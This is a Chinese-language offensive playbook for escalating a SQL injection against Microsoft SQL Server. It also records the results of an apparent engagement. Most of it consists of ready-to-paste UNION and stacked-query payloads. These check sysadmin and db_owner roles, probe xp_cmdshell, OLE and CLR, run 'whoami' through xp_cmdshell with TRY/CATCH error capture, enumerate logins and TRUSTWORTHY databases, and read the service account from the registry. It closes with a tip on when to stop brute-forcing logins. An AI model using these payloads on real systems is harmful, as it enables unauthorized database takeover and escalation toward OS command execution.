## 判据链（在注入点内一次一发，UNION 第一列为回显位）
1. 权限定位：`union select cast(is_srvrolemember('sysadmin') as varchar(2))+cast(is_member('db_owner') as varchar(2)),'b'--`
2. 堆叠 DML 可用性：`;create table dbo.T(a varchar(8000));insert dbo.T values('STACK_OK');--` 下一条请求 UNION 读回。
3. 组件开关（public 可读）：`union select (select name+'='+cast(value_in_use as varchar(5))+'@' from sys.configurations where name like '%xp_cmdshell%' or name like '%Ole Automation%' or name like '%clr enabled%' for xml path('')),'b'--`
4. **xp 调用静默失败时用 TRY/CATCH 取证（关键技巧）**：
   `;BEGIN TRY BEGIN insert dbo.T exec master..xp_cmdshell 'whoami'; insert dbo.T values('ROWS='+cast(@@rowcount as varchar(5))); END END TRY BEGIN CATCH BEGIN insert dbo.T values('ERR:'+cast(ERROR_NUMBER() as varchar(10))+'|'+cast(ERROR_MESSAGE() as varchar(1800))); END END CATCH;--`
   读 T 表得确切错误号（本例 229=EXEC 权限拒绝）。
5. login 普查：`union select isnull(cast(is_srvrolemember('sysadmin','<名>') as varchar(2)),'NL')+'|'+(select name+':'+type_desc+'@' from sys.server_principals for xml path('')),'b'--` —— 若 owner 名不在 principals 里 = 孤儿 SID，EXECUTE AS OWNER 链死。
6. TRUSTWORTHY/owner：`union select (select name+':'+cast(is_trustworthy_on as varchar(1))+':'+isnull(suser_sname(owner_sid),'?')+'@' from sys.databases for xml path('')),'b'--`
7. 服务账号（xp_regread public 可用，**结果集 2 列，表必须 2 列否则报 213 静默吞**）：
   `;insert dbo.T2 exec master..xp_regread 'HKEY_LOCAL_MACHINE','SYSTEM\CurrentControlSet\Services\MSSQLSERVER','ObjectName';--`
8. 1433 端口 TCP 开放≠SQL 可达：impacket TDS 登录若全部 30s 超时（而非 LoginError），是中间设备吞包，停止爆破。

## 本例证伪结论（负面情报）
xp_cmdshell 开启但 db_owner 229；OLE/CLR 关；业务库 TRUSTWORTHY=0；孤儿 owner；无 linked server；xp_dirtree 无错但稳定 0 行。→ db_owner 天花板，OS shell 无链。